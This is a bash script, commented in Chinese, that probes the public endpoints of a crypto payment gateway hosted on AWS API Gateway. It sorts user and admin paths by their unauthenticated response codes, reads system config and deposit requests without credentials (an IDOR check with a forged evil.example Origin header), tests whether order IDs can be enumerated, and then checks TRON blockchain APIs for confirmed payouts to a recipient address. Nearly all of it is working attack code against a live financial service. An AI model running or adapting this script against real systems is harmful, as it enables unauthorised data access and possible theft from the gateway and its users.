#!/usr/bin/env bash
# 加密收银台（AWS API Gateway 型 SPA）public 面三态测绘 + 两个已验证读点
# 用法:
#   GW="https://<id>.execute-api.ap-northeast-1.amazonaws.com/prod/api/v1" \
#   ORDER="R20261104000415406910545" bash crypto_pay_gateway_public_surface.sh
set -u
GW="${GW:?set GW to the /prod/api/v1 base}"
ORDER="${ORDER:-}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36"
C=(curl -sSk --noproxy "*" -A "$UA" -m 20)

echo "== [1] 三态分类（无凭据 GET）: 200=开放 400=存在缺参 401=资金面 404=路径不存在"
for p in /public/system/config /public/deposit-request /public/deposit-requests \
         /public/orders /users/profile /users/merchants /users/transactions \
         /users/balance /admin/config /admin/deposits; do
  code=$("${C[@]}" -o /dev/null -w '%{http_code}' "$GW$p" 2>/dev/null)
  echo "  $(printf '%-28s' "$p") -> $code"
done

echo
echo "== [2] 未鉴权读系统配置"
"${C[@]}" -w '\n[%{http_code}]\n' -H 'Accept: application/json' "$GW/public/system/config"

echo
echo "== [3] 未鉴权读押金请求（需真实订单号）+ 负控"
if [ -n "$ORDER" ]; then
  "${C[@]}" -w '\n[%{http_code}]\n' -H 'Origin: https://evil.example' \
     "$GW/public/deposit-request?request_id=$ORDER"
fi
# 负控：这些必须全是 404 {"success":false,"message":"Deposit Request not found"}
for bad in FAKE123 R r "${ORDER:0:10}"; do
  "${C[@]}" -o /dev/null -w "  negative request_id=$bad -> %{http_code}\n" \
     "$GW/public/deposit-request?request_id=$bad"
done

echo
echo "== [4] 枚举性抽样（订单号 R + 14位时间 + 9位随机，应全 404）"
python3 - "$GW" <<'PY'
import sys, random, subprocess, time
gw = sys.argv[1]
hits = 0
for _ in range(20):
    rid = "R" + time.strftime("%Y%m%d%H%M%S") + "".join(random.choice("0123456789") for _ in range(9))
    code = subprocess.run(["curl","-sSk","--noproxy","*","-o","/dev/null","-w","%{http_code}",
                           f"{gw}/public/deposit-request?request_id={rid}"],
                          capture_output=True, text=True).stdout.strip()
    hits += (code == "200")
print(f"  200 hits = {hits} / 20 (0 => 不可枚举，IDOR 前提需外部单号)")
PY

echo
echo "== [5] 到账核验（唯一出金判据）"
if [ -n "${RECIPIENT:-}" ]; then
  echo "-- TronGrid trc20 only_confirmed:"
  "${C[@]}" "https://api.trongrid.io/v1/accounts/${RECIPIENT}/transactions/trc20?only_confirmed=true&limit=5" \
     | head -c 400; echo
  echo "-- Tronscan relatedAddress total:"
  "${C[@]}" "https://apilist.tronscanapi.com/api/token_trc20/transfers?relatedAddress=${RECIPIENT}&limit=5" \
     | head -c 400; echo
fi